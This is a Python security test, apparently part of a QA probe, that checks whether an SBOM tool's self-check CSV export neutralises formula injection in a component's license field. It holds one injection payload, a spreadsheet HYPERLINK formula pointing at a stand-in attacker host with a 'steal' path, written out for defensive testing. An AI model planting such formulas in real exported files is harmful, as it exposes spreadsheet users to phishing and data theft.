"""QA/security adversarial probe - track sec, 2026-12-11 session.

CSV/formula injection (OWASP "CSV Injection"): a cell whose text starts with ``=``, ``+``, ``-`` or ``@`` is
interpreted as a formula by Excel/LibreOffice/Google Sheets when the file is opened, regardless of whether
the CSV writer quoted the field (quoting protects comma/structure parsing, not formula evaluation). The
self-check sheet (selfcheck.to_csv, bts_sbom_app/selfcheck.py) writes component name/version/license/files
straight from the scanned project's record with no neutralisation - and those fields are attacker-influenced
(a scanned repo's own package metadata, e.g. a crafted ``license`` string, lands verbatim in the License
column). No CSV export in this codebase neutralises a leading =/+/-/@ (grep across bts_sbom_app/*.py for a
mitigation marker found none - also true of binscan.py, cra.py, srcscan.py, and the code-metrics CSV in
server.py, so this is a repo-wide pattern, not a one-off).
"""
from __future__ import annotations

import csv
import io

import pytest

from bts_sbom_app import selfcheck

PAYLOAD = '=HYPERLINK("http://evil.example/steal","click me")'


def test_selfcheck_csv_neutralises_formula_payload_in_license_field():
    rec = {"name": "demo", "components": [{"name": "evil-pkg", "version": "1.0", "license": PAYLOAD,
                                            "ecosystem": "PyPI", "vulns": 0, "files": ["a.py"]}]}
    text = selfcheck.to_csv(rec)
    row = next(iter(csv.reader(io.StringIO(text))))  # header
    data_row = list(csv.reader(io.StringIO(text)))[1]
    license_cell = data_row[2]
    # correct behaviour: a formula-triggering leading character is neutralised (e.g. prefixed with a tab
    # or an apostrophe) before the value ever reaches a spreadsheet cell
    assert not license_cell.startswith(("=", "+", "-", "@")), "formula payload reached the CSV unescaped: %r" % license_cell
